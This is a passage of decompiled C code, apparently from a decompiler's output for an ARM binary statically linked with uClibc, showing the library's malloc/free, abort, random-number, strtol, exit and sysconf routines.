  *param_1 = uVar4 & 0xfffffffd;
  puVar8 = param_1 + 1;
  do {
    piVar2 = (int *)*puVar8;
    if (piVar2 != (int *)0x0) {
      *puVar8 = 0;
      do {
        uVar12 = piVar2[1] & 0xfffffffe;
        uVar1 = (int)piVar2 + uVar12;
        piVar10 = (int *)piVar2[2];
        uVar9 = *(uint *)(uVar1 + 4);
        if ((piVar2[1] & 1U) == 0) {
          iVar7 = *piVar2;
          piVar5 = (int *)((int)piVar2 - iVar7);
          iVar11 = piVar5[2];
          piVar2 = *(int **)(iVar11 + 0xc);
          iVar3 = piVar5[3];
          if ((piVar2 != piVar5) || (*(int **)(iVar3 + 8) != piVar2)) goto LAB_0001d19c;
          *(int *)(iVar3 + 8) = iVar11;
          *(int *)(iVar11 + 0xc) = iVar3;
          uVar12 = uVar12 + iVar7;
        }
        uVar9 = uVar9 & 0xfffffffc;
        if (uVar1 == param_1[0xb]) {
          piVar2[1] = uVar12 + uVar9 | 1;
          param_1[0xb] = (uint)piVar2;
        }
        else {
          uVar6 = *(uint *)(uVar1 + uVar9 + 4);
          *(uint *)(uVar1 + 4) = uVar9;
          if ((uVar6 & 1) == 0) {
            iVar7 = *(int *)(uVar1 + 8);
            iVar3 = *(int *)(uVar1 + 0xc);
            if ((*(uint *)(iVar7 + 0xc) != uVar1) || (*(uint *)(iVar3 + 8) != uVar1)) {
LAB_0001d19c:
              abort();
            }
            *(int *)(iVar3 + 8) = iVar7;
            *(int *)(iVar7 + 0xc) = iVar3;
            uVar12 = uVar12 + uVar9;
          }
          uVar1 = param_1[0xf];
          param_1[0xf] = (uint)piVar2;
          *(int **)(uVar1 + 0xc) = piVar2;
          *(uint *)((int)piVar2 + uVar12) = uVar12;
          piVar2[1] = uVar12 | 1;
          piVar2[2] = uVar1;
          piVar2[3] = (int)(param_1 + 0xd);
        }
        piVar2 = piVar10;
      } while (piVar10 != (int *)0x0);
    }
    if (puVar8 == param_1 + ((uVar4 >> 3) - 1)) {
      return;
    }
    puVar8 = puVar8 + 1;
  } while( true );
}

// ---- free @ 0001d270 ----

void free(void *__ptr)

{
  int iVar1;
  int iVar2;
  size_t __len;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint *puVar10;
  int iVar11;
  undefined1 auStack_28 [16];
  
  iVar8 = DAT_0001d490 + 0x1d288;
  if (__ptr != (void *)0x0) {
    uVar6 = *(undefined4 *)(iVar8 + DAT_0001d494);
    (**(code **)(iVar8 + DAT_0001d49c))(auStack_28,*(undefined4 *)(iVar8 + DAT_0001d498),uVar6);
    (**(code **)(iVar8 + DAT_0001d4a0))(uVar6);
    puVar10 = *(uint **)(iVar8 + DAT_0001d4a4);
    uVar3 = *(uint *)((int)__ptr + -4);
    uVar5 = *puVar10;
    uVar9 = uVar3 & 0xfffffffc;
    uVar7 = (int)__ptr - 8;
    if (uVar5 < uVar9) {
      if ((uVar3 & 2) == 0) {
        *puVar10 = uVar5 | 1;
        iVar11 = uVar7 + uVar9;
        uVar3 = *(uint *)(iVar11 + 4);
        if ((*(uint *)((int)__ptr + -4) & 1) == 0) {
          iVar2 = *(int *)((int)__ptr + -8);
          uVar5 = uVar7 - iVar2;
          iVar4 = *(int *)(uVar5 + 8);
          uVar7 = *(uint *)(iVar4 + 0xc);
          iVar1 = *(int *)(uVar5 + 0xc);
          if ((uVar7 != uVar5) || (*(uint *)(iVar1 + 8) != uVar7)) goto LAB_0001d3ac;
          *(int *)(iVar1 + 8) = iVar4;
          *(int *)(iVar4 + 0xc) = iVar1;
          uVar9 = uVar9 + iVar2;
        }
        uVar3 = uVar3 & 0xfffffffc;
        if (iVar11 == *(int *)(*(int *)(iVar8 + DAT_0001d4a4) + 0x2c)) {
          uVar9 = uVar9 + uVar3;
          *(uint *)(*(int *)(iVar8 + DAT_0001d4a4) + 0x2c) = uVar7;
          *(uint *)(uVar7 + 4) = uVar9 | 1;
        }
        else {
          uVar5 = *(uint *)(iVar11 + uVar3 + 4);
          *(uint *)(iVar11 + 4) = uVar3;
          if ((uVar5 & 1) == 0) {
            iVar1 = *(int *)(iVar11 + 8);
            iVar2 = *(int *)(iVar11 + 0xc);
            if ((*(int *)(iVar1 + 0xc) != iVar11) || (*(int *)(iVar2 + 8) != iVar11)) {
LAB_0001d3ac:
              abort();
            }
            *(int *)(iVar2 + 8) = iVar1;
            *(int *)(iVar1 + 0xc) = iVar2;
            uVar9 = uVar9 + uVar3;
          }
          iVar1 = *(int *)(iVar8 + DAT_0001d4a4);
          iVar11 = *(int *)(iVar1 + 0x3c);
          *(int *)(uVar7 + 0xc) = iVar1 + 0x34;
          *(int *)(uVar7 + 8) = iVar11;
          *(uint *)(uVar7 + 4) = uVar9 | 1;
          *(uint *)(uVar7 + uVar9) = uVar9;
          *(uint *)(iVar11 + 0xc) = uVar7;
          *(uint *)(iVar1 + 0x3c) = uVar7;
        }
        if (0x1ffff < uVar9) {
          puVar10 = *(uint **)(iVar8 + DAT_0001d4a4);
          if ((*puVar10 & 2) != 0) {
            __malloc_consolidate(puVar10);
          }
          if (puVar10[0xd1] <= (*(uint *)(puVar10[0xb] + 4) & 0xfffffffc)) {
            __malloc_trim(puVar10[0xd2],puVar10);
          }
        }
      }
      else {
        iVar11 = *(int *)((int)__ptr + -8);
        __len = uVar9 + iVar11;
        puVar10[0xd9] = puVar10[0xd9] - __len;
        puVar10[0xd4] = puVar10[0xd4] - 1;
        munmap((void *)(uVar7 - iVar11),__len);
      }
    }
    else {
      *puVar10 = uVar5 | 3;
      *(uint *)__ptr = puVar10[(uVar3 >> 3) - 1];
      puVar10[(uVar3 >> 3) - 1] = uVar7;
    }
    (**(code **)(iVar8 + DAT_0001d4a8))(auStack_28,1);
  }
  return;
}

// ---- malloc_trim @ 0001d4ac ----

void malloc_trim(undefined4 param_1)

{
  undefined4 uVar1;
  
  uVar1 = *(undefined4 *)(DAT_0001d4e4 + 120000 + DAT_0001d4e8);
  __malloc_consolidate(uVar1);
  __malloc_trim(param_1,uVar1);
  return;
}

// ---- abort @ 0001d4ec ----
void abort(void)

{
  int iVar1;
  int iVar2;
  ulong local_10;
  ulong local_c;
  ulong local_8;
  ulong local_4;
  
  iVar2 = DAT_0001d600 + 0x1d4fc;
  (**(code **)(iVar2 + DAT_0001d608))(iVar2 + DAT_0001d604);
  local_8 = 0x20;
  local_4 = 0;
  sigprocmask(1,(sigset_t *)&local_8,(sigset_t *)0x0);
  if (*(int *)(iVar2 + DAT_0001d60c) != 0) goto LAB_0001d580;
  *(undefined4 *)(iVar2 + DAT_0001d60c) = 1;
  while( true ) {
    iVar1 = iVar2 + DAT_0001d604;
    (**(code **)(iVar2 + DAT_0001d610))(iVar1);
    raise(6);
    (**(code **)(iVar2 + DAT_0001d608))(iVar1);
LAB_0001d580:
    if (*(int *)(iVar2 + DAT_0001d60c) != 1) break;
    *(undefined4 *)(iVar2 + DAT_0001d60c) = 2;
    memset((sigaction *)&stack0xffffffe4,0,0x14);
    local_c = 0xffffffff;
    local_10 = 0xffffffff;
    sigaction(6,(sigaction *)&stack0xffffffe4,(sigaction *)0x0);
  }
  if (*(int *)(iVar2 + DAT_0001d60c) != 2) {
    if (*(int *)(iVar2 + DAT_0001d60c) != 3) {
      abort();
    }
    *(undefined4 *)(iVar2 + DAT_0001d60c) = 4;
    _exit(0x7f);
  }
  *(undefined4 *)(iVar2 + DAT_0001d60c) = 3;
  abort();
}

// ---- rand @ 0001d614 ----
int rand(void)

{
  long lVar1;
  
  lVar1 = random();
  return lVar1;
}

// ---- random @ 0001d62c ----
long random(void)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_24 [16];
  long local_14;
  
  iVar1 = DAT_0001d6b4 + 0x1d644;
  iVar2 = iVar1 + DAT_0001d6b8;
  (**(code **)(iVar1 + DAT_0001d6c0))(auStack_24,*(undefined4 *)(iVar1 + DAT_0001d6bc),iVar2);
  (**(code **)(iVar1 + DAT_0001d6c4))(iVar2);
  random_r((random_data *)(iVar1 + DAT_0001d6c8),&local_14);
  (**(code **)(iVar1 + DAT_0001d6cc))(auStack_24,1);
  return local_14;
}

// ---- setstate @ 0001d6d0 ----

char * setstate(char *__statebuf)

{
  int iVar1;
  int32_t *piVar2;
  int iVar3;
  undefined1 auStack_20 [16];
  
  iVar3 = DAT_0001d76c + 0x1d6e4;
  iVar1 = iVar3 + DAT_0001d770;
  (**(code **)(iVar3 + DAT_0001d778))(auStack_20,*(undefined4 *)(iVar3 + DAT_0001d774),iVar1);
  (**(code **)(iVar3 + DAT_0001d77c))(iVar1);
  piVar2 = ((random_data *)(iVar3 + DAT_0001d780))->state;
  iVar1 = setstate_r(__statebuf,(random_data *)(iVar3 + DAT_0001d780));
  if (iVar1 < 0) {
    piVar2 = (int32_t *)0x0;
  }
  else {
    piVar2 = piVar2 + -1;
  }
  (**(code **)(iVar3 + DAT_0001d784))(auStack_20,1);
  return (char *)piVar2;
}

// ---- initstate @ 0001d788 ----

char * initstate(uint __seed,char *__statebuf,size_t __statelen)

{
  int iVar1;
  int iVar2;
  int32_t *piVar3;
  undefined1 auStack_30 [20];
  
  iVar1 = DAT_0001d82c + 0x1d79c;
  iVar2 = iVar1 + DAT_0001d830;
  (**(code **)(iVar1 + DAT_0001d838))(auStack_30,*(undefined4 *)(iVar1 + DAT_0001d834),iVar2);
  (**(code **)(iVar1 + DAT_0001d83c))(iVar2);
  piVar3 = ((random_data *)(iVar1 + DAT_0001d840))->state;
  initstate_r(__seed,__statebuf,__statelen,(random_data *)(iVar1 + DAT_0001d840));
  (**(code **)(iVar1 + DAT_0001d844))(auStack_30,1);
  return (char *)(piVar3 + -1);
}

// ---- srandom @ 0001d848 ----

void srandom(uint __seed)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_28 [20];
  
  iVar1 = DAT_0001d8d0 + 0x1d85c;
  iVar2 = iVar1 + DAT_0001d8d4;
  (**(code **)(iVar1 + DAT_0001d8dc))(auStack_28,*(undefined4 *)(iVar1 + DAT_0001d8d8),iVar2);
  (**(code **)(iVar1 + DAT_0001d8e0))(iVar2);
  srandom_r(__seed,(random_data *)(iVar1 + DAT_0001d8e4));
  (**(code **)(iVar1 + DAT_0001d8e8))(auStack_28,1);
  return;
}

// ---- random_r @ 0001d8ec ----

int random_r(random_data *__buf,int32_t *__result)

{
  uint *puVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint *puVar6;
  
  puVar6 = (uint *)__buf->state;
  if ((char)__buf->rand_type == '\0') {
    uVar5 = *puVar6 * DAT_0001d978 + 0x3039 & 0x7fffffff;
    *puVar6 = uVar5;
    *__result = uVar5;
  }
  else {
    puVar3 = (uint *)__buf->fptr;
    puVar1 = (uint *)(__buf->rptr + 1);
    uVar5 = *__buf->rptr + *puVar3;
    puVar4 = puVar3 + 1;
    *puVar3 = uVar5;
    puVar2 = (uint *)__buf->rand_deg;
    *__result = uVar5 >> 1;
    puVar3 = puVar6;
    if ((puVar4 < puVar2) && (puVar3 = puVar4, puVar2 <= puVar1)) {
      puVar1 = puVar6;
    }
    __buf->rptr = (int32_t *)puVar1;
    __buf->fptr = (int32_t *)puVar3;
  }
  return 0;
}

// ---- srandom_r @ 0001d97c ----

int srandom_r(uint __seed,random_data *__buf)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int extraout_r1;
  uint *puVar5;
  uint *puVar6;
  int iVar7;
  int32_t aiStack_2c [2];
  
  iVar3 = __buf->rand_type;
  if ((byte)__buf->rand_type < 5) {
    puVar5 = (uint *)__buf->state;
    if (__seed == 0) {
      __seed = 1;
    }
    *puVar5 = __seed;
    iVar2 = DAT_0001da4c;
    iVar1 = DAT_0001da48;
    if ((char)iVar3 != '\0') {
      iVar7 = (int)*(char *)((int)&__buf->rand_type + 1);
      iVar3 = 1;
      puVar6 = puVar5;
      while (iVar3 < iVar7) {
        __aeabi_idivmod(__seed,DAT_0001da50);
        iVar4 = __divsi3(__seed,DAT_0001da50);
        __seed = extraout_r1 * iVar1 - iVar4 * iVar2;
        if ((int)__seed < 0) {
          __seed = __seed + 0x7fffffff;
        }
        puVar6 = puVar6 + 1;
        *puVar6 = __seed;
        iVar3 = iVar3 + 1;
      }
      iVar7 = iVar7 * 10;
      __buf->fptr = (int32_t *)(puVar5 + *(char *)((int)&__buf->rand_type + 2));
      __buf->rptr = (int32_t *)puVar5;
      while (iVar7 = iVar7 + -1, -1 < iVar7) {
        random_r(__buf,aiStack_2c);
      }
    }
    iVar3 = 0;
  }
  else {
    iVar3 = -1;
  }
  return iVar3;
}

// ---- initstate_r @ 0001da54 ----

int initstate_r(uint __seed,char *__statebuf,size_t __statelen,random_data *__buf)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int extraout_r3;
  int extraout_r3_00;
  int iVar4;
  int32_t *piVar5;
  
  if (__statelen < 0x80) {
    if (__statelen < 0x20) {
      if (__statelen < 8) {
        iVar4 = __aeabi_read_tp();
        *(undefined4 *)(iVar4 + *(int *)(extraout_r3_00 + 0x1db1c)) = 0x16;
        *(undefined4 *)(iVar4 + *(int *)(DAT_0001db48 + 0x1db2c)) = 0x16;
        return -1;
      }
      iVar4 = 0;
    }
    else if (__statelen < 0x40) {
      iVar4 = 1;
    }
    else {
      iVar4 = 2;
    }
  }
  else if (__statelen < 0x100) {
    iVar4 = 3;
  }
  else {
    iVar4 = 4;
  }
  iVar3 = DAT_0001db3c + 0x1da68 + DAT_0001db40;
  iVar1 = *(int *)(iVar3 + iVar4 * 4 + 0x14);
  piVar5 = (int32_t *)(__statebuf + 4);
  uVar2 = *(undefined4 *)(iVar3 + iVar4 * 4);
  __buf->rand_deg = (int)(piVar5 + iVar1);
  *(char *)((int)&__buf->rand_type + 2) = (char)uVar2;
  *(char *)((int)&__buf->rand_type + 1) = (char)iVar1;
  *(char *)&__buf->rand_type = (char)iVar4;
  __buf->state = piVar5;
  srandom_r(__seed,__buf);
  iVar1 = extraout_r3;
  if (iVar4 != 0) {
    iVar1 = ((int)__buf->rptr - (int)piVar5 >> 2) * 5 + iVar4;
  }
  __statebuf[0] = '\0';
  __statebuf[1] = '\0';
  __statebuf[2] = '\0';
  __statebuf[3] = '\0';
  if (iVar4 != 0) {
    *(int *)__statebuf = iVar1;
  }
  return 0;
}

// ---- setstate_r @ 0001db4c ----

int setstate_r(char *__statebuf,random_data *__buf)

{
  char cVar1;
  int32_t *piVar2;
  int iVar3;
  uint extraout_r1;
  int extraout_r1_00;
  int32_t *in_r3;
  int iVar4;
  int extraout_r3;
  int iVar5;
  int32_t *piVar6;
  undefined4 uVar7;
  
  cVar1 = (char)__buf->rand_type;
  if (cVar1 != '\0') {
    in_r3 = __buf->rptr;
  }
  piVar6 = (int32_t *)(__statebuf + 4);
  piVar2 = __buf->state;
  if (cVar1 != '\0') {
    piVar2[-1] = ((int)in_r3 - (int)piVar2 >> 2) * 5 + (int)cVar1;
  }
  else {
    piVar2[-1] = 0;
  }
  uVar7 = *(undefined4 *)__statebuf;
  __aeabi_idivmod(uVar7,5);
  if (extraout_r1 < 5) {
    iVar4 = DAT_0001dc2c + 0x1dba8 + DAT_0001dc30;
    iVar5 = *(int *)(iVar4 + extraout_r1 * 4 + 0x14);
    iVar4 = *(int *)(iVar4 + extraout_r1 * 4);
    *(char *)((int)&__buf->rand_type + 1) = (char)iVar5;
    *(char *)((int)&__buf->rand_type + 2) = (char)iVar4;
    *(char *)&__buf->rand_type = (char)extraout_r1;
    if (extraout_r1 != 0) {
      iVar3 = __divsi3(uVar7,5);
      __buf->rptr = piVar6 + iVar3;
      __aeabi_idivmod(iVar4 + iVar3,iVar5);
      __buf->fptr = piVar6 + extraout_r1_00;
    }
    iVar4 = 0;
    __buf->rand_deg = (int)(piVar6 + iVar5);
    __buf->state = piVar6;
  }
  else {
    iVar4 = __aeabi_read_tp();
    *(undefined4 *)(iVar4 + *(int *)(extraout_r3 + 0x1dc1c)) = 0x16;
    iVar4 = -1;
  }
  return iVar4;
}

// ---- atoi @ 0001dc38 ----

int atoi(char *__nptr)

{
  long lVar1;
  
  lVar1 = strtol(__nptr,(char **)0x0,10);
  return lVar1;
}

// ---- strtol @ 0001dc58 ----

long strtol(char *__nptr,char **__endptr,int __base)

{
  long lVar1;
  
  lVar1 = _stdlib_strto_l();
  return lVar1;
}

// ---- _stdlib_strto_l @ 0001dc74 ----

uint _stdlib_strto_l(byte *param_1,undefined4 *param_2,uint param_3,int param_4)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint extraout_r1;
  uint uVar5;
  byte bVar6;
  int extraout_r2;
  uint uVar7;
  uint extraout_r3;
  int extraout_r3_00;
  byte *pbVar8;
  byte *pbVar9;
  undefined8 uVar10;
  
  pbVar9 = param_1;
  while( true ) {
    uVar4 = (uint)*pbVar9;
    uVar1 = *(ushort *)(uVar4 * 2 + *(int *)(DAT_0001de3c + 0x1dc8c + DAT_0001de40));
    uVar7 = uVar1 & 0x20;
    if ((uVar1 & 0x20) == 0) break;
    pbVar9 = pbVar9 + 1;
  }
  if (uVar4 != 0x2b) {
    if (uVar4 != 0x2d) goto LAB_0001dcdc;
    uVar7 = 1;
  }
  pbVar9 = pbVar9 + 1;
LAB_0001dcdc:
  if ((param_3 & 0xffffffef) == 0) {
    uVar4 = param_3 + 10;
    pbVar8 = pbVar9;
    if (*pbVar9 == 0x30) {
      param_1 = pbVar9 + 1;
      uVar4 = param_3 + 8;
      pbVar8 = param_1;
      if ((*param_1 | 0x20) == 0x78) {
        uVar4 = uVar4 * 2;
        pbVar8 = pbVar9 + 2;
      }
    }
    pbVar9 = pbVar8;
    param_3 = uVar4;
    if (0xf < (int)uVar4) {
      param_3 = 0x10;
    }
  }
  if (param_3 - 2 < 0x23) {
    __aeabi_uidivmod(0xffffffff,param_3);
    uVar2 = __aeabi_uidiv(0xffffffff,param_3);
    uVar3 = uVar2;
    uVar4 = 0;
    while( true ) {
      uVar5 = (uint)(byte)(*pbVar9 - 0x30);
      bVar6 = *pbVar9 | 0x20;
      if (9 < uVar5) {
        uVar5 = 0x28;
        if (0x60 < bVar6) {
          uVar5 = (uint)(byte)(bVar6 + 0xa9);
        }
      }
      if ((int)param_3 <= (int)uVar5) break;
      pbVar9 = pbVar9 + 1;
      param_1 = pbVar9;
      if ((uVar2 < uVar4) || ((extraout_r1 & 0xff) < uVar5 && uVar4 == uVar2)) {
        uVar3 = __aeabi_read_tp(uVar3,uVar5,DAT_0001de44,param_4);
        uVar7 = uVar7 & extraout_r3;
        *(undefined4 *)(uVar3 + *(int *)(extraout_r2 + 0x1dde0)) = 0x22;
        uVar4 = 0xffffffff;
      }
      else {
        uVar4 = param_3 * uVar4 + uVar5;
      }
    }
  }
  else {
    uVar4 = 0;
  }
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = param_1;
  }
  if (uVar7 == 0) {
    uVar3 = 0x7fffffff;
  }
  else {
    uVar3 = 0x80000000;
  }
  if (param_4 != 0 && uVar3 < uVar4) {
    uVar10 = __aeabi_read_tp();
    uVar4 = (uint)((ulonglong)uVar10 >> 0x20);
    *(undefined4 *)((int)uVar10 + *(int *)(extraout_r3_00 + 0x1de1c)) = 0x22;
  }
  if (uVar7 != 0) {
    uVar4 = -uVar4;
  }
  return uVar4;
}

// ---- strtouq @ 0001de4c ----

uintmax_t strtouq(char *__nptr,char **__endptr,int __base)

{
  uintmax_t uVar1;
  
  uVar1 = _stdlib_strto_ll();
  return uVar1;
}

// ---- _stdlib_strto_ll @ 0001de68 ----
ulonglong _stdlib_strto_ll(byte *param_1,undefined4 *param_2,uint param_3,uint param_4)

{
  ushort uVar1;
  ulonglong uVar2;
  longlong lVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  uint extraout_r2;
  byte bVar8;
  uint uVar9;
  uint uVar10;
  int extraout_r3;
  undefined4 unaff_r5;
  undefined4 unaff_r6;
  byte *pbVar11;
  byte *pbVar12;
  undefined4 uVar13;
  uint unaff_r8;
  undefined4 uVar14;
  int unaff_r9;
  
  pbVar11 = param_1;
  while( true ) {
    uVar6 = (uint)*pbVar11;
    uVar1 = *(ushort *)(uVar6 * 2 + *(int *)(DAT_0001e0b0 + 0x1de80 + DAT_0001e0b4));
    uVar9 = uVar1 & 0x20;
    if ((uVar1 & 0x20) == 0) break;
    pbVar11 = pbVar11 + 1;
  }
  if (uVar6 != 0x2b) {
    if (uVar6 != 0x2d) goto LAB_0001ded0;
    uVar9 = 1;
  }
  pbVar11 = pbVar11 + 1;
LAB_0001ded0:
  pbVar12 = pbVar11;
  uVar6 = param_3;
  if ((param_3 & 0xffffffef) == 0) {
    uVar6 = param_3 + 10;
    if (*pbVar11 == 0x30) {
      param_1 = pbVar11 + 1;
      uVar6 = param_3 + 8;
      pbVar12 = param_1;
      if ((*param_1 | 0x20) == 0x78) {
        uVar6 = uVar6 * 2;
        pbVar12 = pbVar11 + 2;
      }
    }
    if (0xf < (int)uVar6) {
      uVar6 = 0x10;
    }
  }
  uVar10 = uVar6 - 2;
  if (uVar10 < 0x23) {
    unaff_r5 = 0;
    unaff_r6 = 0;
  }
  uVar2 = CONCAT44(unaff_r6,unaff_r5);
  if (uVar10 < 0x23) {
    unaff_r9 = (int)uVar6 >> 0x1f;
    unaff_r8 = uVar6;
  }
  if (uVar10 < 0x23) {
    while( true ) {
      iVar5 = DAT_0001e0b8;
      uVar10 = (uint)(byte)(*pbVar12 - 0x30);
      if (9 < uVar10) {
        bVar8 = *pbVar12 | 0x20;
        if (bVar8 < 0x61) {
          uVar10 = 0x28;
        }
        else {
          uVar10 = (uint)(byte)(bVar8 + 0xa9);
        }
      }
      if ((int)uVar6 <= (int)uVar10) break;
      param_1 = pbVar12 + 1;
      pbVar12 = param_1;
      if (uVar2 < 0x400000000000000) {
        uVar2 = (ulonglong)unaff_r8 * (uVar2 & 0xffffffff) +
                CONCAT44(unaff_r8 * (int)(uVar2 >> 0x20) + (uint)uVar2 * unaff_r9,uVar10);
      }
      else {
        uVar10 = uVar6 * ((uint)uVar2 & 0xff) + uVar10;
        lVar3 = (uVar2 >> 8) * CONCAT44(unaff_r9,unaff_r8);
        uVar4 = (uint)lVar3;
        iVar7 = (int)((ulonglong)lVar3 >> 0x20);
        if (iVar7 + (uint)CARRY4(uVar4,uVar10 >> 8) < 0x1000000) {
          uVar2 = CONCAT44((iVar7 * 0x100 | uVar4 >> 0x18) + (uint)CARRY4(uVar4 * 0x100,uVar10),
                           uVar4 * 0x100 + uVar10);
        }
        else {
          iVar7 = __aeabi_read_tp(uVar4,iVar7,param_4);
          uVar9 = uVar9 & extraout_r2;
          uVar2 = 0xffffffffffffffff;
          *(undefined4 *)(iVar7 + *(int *)(iVar5 + 0x1e000)) = 0x22;
        }
      }
    }
  }
  else {
    uVar2 = 0;
  }
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = param_1;
  }
  if (uVar9 == 0) {
    uVar14 = 0x7fffffff;
    uVar13 = 0xffffffff;
  }
  else {
    uVar14 = 0x80000000;
    uVar13 = 0;
  }
  if (param_4 != 0) {
    param_4 = 1;
  }
  if ((param_4 & CONCAT44(uVar14,uVar13) < uVar2) != 0) {
    iVar5 = __aeabi_read_tp();
    *(undefined4 *)(iVar5 + *(int *)(extraout_r3 + 0x1e080)) = 0x22;
    uVar2 = CONCAT44(uVar14,uVar13);
  }
  if (uVar9 != 0) {
    uVar2 = CONCAT44(-((int)(uVar2 >> 0x20) + (uint)((int)uVar2 != 0)),-(int)uVar2);
  }
  return uVar2;
}

// ---- exit @ 0001e0c0 ----

void exit(int __status)

{
  undefined4 uVar1;
  int iVar2;
  undefined1 auStack_10 [16];
  
  iVar2 = DAT_0001e164 + 0x1e0d0;
  uVar1 = *(undefined4 *)(iVar2 + DAT_0001e168);
  (**(code **)(iVar2 + DAT_0001e170))(auStack_10,*(undefined4 *)(iVar2 + DAT_0001e16c),uVar1);
  (**(code **)(iVar2 + DAT_0001e174))(uVar1);
  if (*(code **)(iVar2 + DAT_0001e178) != (code *)0x0) {
    (**(code **)(iVar2 + DAT_0001e178))(__status);
  }
  (**(code **)(iVar2 + DAT_0001e17c))(auStack_10,1);
  __uClibc_fini();
  if ((code *)(iVar2 + DAT_0001e180) != (code *)0x0) {
    (*(code *)(iVar2 + DAT_0001e180))();
  }
  _exit(__status);
}

// ---- nprocessors_onln @ 0001e184 ----

int nprocessors_onln(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 *local_24 [2];
  
  iVar5 = DAT_0001e2ac + 0x1e198;
  iVar6 = 0;
  local_24[0] = (undefined4 *)0x0;
  iVar1 = __GI_config_open(iVar5 + DAT_0001e2b0);
  iVar3 = DAT_0001e2b8;
  if (iVar1 == 0) {
    iVar1 = __GI_config_open(iVar5 + DAT_0001e2c0);
    if (iVar1 == 0) {
      iVar6 = 0;
    }
    else {
      pcVar4 = (char *)(iVar5 + DAT_0001e2c4);
      iVar5 = iVar5 + DAT_0001e2c8;
      while (iVar3 = __GI_config_read(iVar1,local_24,DAT_0001e2cc,iVar5), iVar3 != 0) {
        iVar3 = strcmp(pcVar4,(char *)*local_24[0]);
        if (iVar3 == 0) {
          iVar6 = iVar6 + 1;
        }
      }
    }
  }
  else {
    iVar7 = iVar5 + DAT_0001e2b4;
    while (iVar2 = __GI_config_read(iVar1,local_24,DAT_0001e2bc,iVar7), iVar2 != 0) {
      pcVar4 = (char *)*local_24[0];
      if ((((*pcVar4 == 'c') && (pcVar4[1] == 'p')) && (pcVar4[2] == 'u')) &&
         ((*(ushort *)((uint)(byte)pcVar4[3] * 2 + *(int *)(iVar5 + iVar3)) & 8) != 0)) {
        iVar6 = iVar6 + 1;
      }
    }
  }
  __GI_config_close(iVar1);
  if (iVar6 == 0) {
    iVar6 = 1;
  }
  return iVar6;
}

// ---- sysconf @ 0001e2d0 ----
long sysconf(int __name)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  DIR *__dirp;
  dirent64 *pdVar5;
  long lVar6;
  undefined4 in_r1;
  int extraout_r2;
  int iVar7;
  int iVar8;
  rlimit local_28;
  
  iVar7 = DAT_0001e8c8 + 0x1e2e4;
  switch(__name) {
  case 0:
    iVar7 = getrlimit(RLIMIT_STACK,&local_28);
    if ((iVar7 == 0) && (0x7ffff < local_28.rlim_cur)) {
      return local_28.rlim_cur >> 2;
    }
    return 0x20000;
  case 1:
    return -1;
  case 2:
    return 100;
  case 3:
    return 0x10000;
  case 4:
    iVar7 = getdtablesize();
    return iVar7;
  case 5:
    return 0x10;
  case 6:
    return 6;
  case 7:
    return 1;
  case 8:
    return 1;
  case 9:
    return 1;
  case 10:
    return 1;
  case 0xb:
    return 1;
  case 0xc:
    return 1;
  case 0xd:
    return 1;
  case 0xe:
    return 1;
  case 0xf:
    return 1;
  case 0x10:
    return 1;
  case 0x11:
    return 1;
  case 0x12:
    return 1;
  case 0x13:
    return 1;
  case 0x14:
    return 1;
  case 0x15:
    return 1;
  case 0x16:
    return 1;
  case 0x17:
    return -1;
  case 0x18:
    return -1;
  case 0x19:
    return 0x14;
  case 0x1a:
    return 0x7fffffff;
  case 0x1b:
    return -1;
  case 0x1c:
    return 0x8000;
  case 0x1d:
    return DAT_0001e8ec;
  case 0x1e:
    iVar7 = getpagesize();
    return iVar7;
  case 0x1f:
    return 0x20;
  case 0x20:
    return -1;
  case 0x21:
    return 0x7fffffff;
  case 0x22:
    return -1;
  case 0x23:
    return -1;
  case 0x24:
    return 99;
  case 0x25:
    return 0x800;
  case 0x26:
    return 99;
  case 0x27:
    return 1000;
  case 0x28:
    return 0xff;
  case 0x29:
    return -1;
  case 0x2a:
    return 0x20;
  case 0x2b:
    return 0x800;
  case 0x2c:
    return DAT_0001e8f0;
  case 0x2d:
    return 0x800;
  case 0x2e:
    return DAT_0001e8ec;
  case 0x2f:
    return DAT_0001e8ec;
  case 0x30:
    return DAT_0001e8ec;
  case 0x31:
    return -1;
  case 0x32:
    return -1;
  case 0x33:
    return DAT_0001e8ec;
  case 0x34:
    return -1;
  case 0x35:
    return -1;
  case 0x36:
    return -1;
  case 0x37:
    return -1;
  case 0x38:
    return -1;
  case 0x39:
    return -1;
  case 0x3a:
    return -1;
  case 0x3b:
    return -1;
  case 0x3c:
    return 0x400;
  case 0x3d:
    return -1;
  case 0x3e:
    return -1;
  case 0x3f:
    return -1;
  case 0x40:
    return -1;
  case 0x41:
    return -1;
  case 0x42:
    return -1;
  case 0x43:
    return 1;
  case 0x44:
    return 1;
  case 0x45:
    return 0x100;
  case 0x46:
    return 0x100;
  case 0x47:
    return 0x100;
  case 0x48:
    return 0x20;
  case 0x49:
    return 4;
  case 0x4a:
    return 0x400;
  case 0x4b:
    return 0x4000;
  case 0x4c:
    return -1;
  case 0x4d:
    return 1;
  case 0x4e:
    return 1;
  case 0x4f:
    return 1;
  case 0x50:
    return 1;
  case 0x51:
    return 1;
  case 0x52:
    return 1;
  case 0x53:
    __dirp = opendir((char *)(iVar7 + DAT_0001e8d4));
    iVar4 = DAT_0001e8e0;
    uVar3 = DAT_0001e8dc;
    uVar2 = DAT_0001e8d8;
    if (__dirp == (DIR *)0x0) {
      iVar8 = nprocessors_onln();
    }
    else {
      iVar8 = 0;
      while (pdVar5 = readdir64(__dirp), pdVar5 != (dirent64 *)0x0) {
        uVar1._0_1_ = pdVar5->d_type;
        uVar1._1_1_ = pdVar5->d_name[0];
        if (((uVar1 == uVar2) && (*(ushort *)(pdVar5->d_name + 1) == uVar3)) &&
